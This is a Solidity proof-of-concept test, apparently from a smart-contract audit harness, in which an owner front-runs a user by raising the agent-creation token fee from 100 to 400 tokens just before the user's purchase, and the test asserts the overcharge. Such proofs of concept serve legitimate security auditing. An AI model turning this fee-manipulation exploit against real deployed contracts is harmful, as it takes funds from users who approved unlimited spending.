// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L00_r1 is ExhibitHarness {
    address constant USER = address(0xBEEF);
    address constant ATTACKER = address(0xA11CE);

    function _setup() private {
        mockToken.mint(USER, 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.transferOwnership(ATTACKER);
    }

    function exploit() internal override {
        _setup();

        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        vm.prank(ATTACKER);
        blueprint.setCreateAgentTokenCost(address(mockToken), 400e18);

        vm.prank(USER);
        blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );

        assertEq(mockToken.balanceOf(USER), 600e18, "user charged 400e18");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            400e18,
            "fee wallet received 400e18"
        );
    }
}
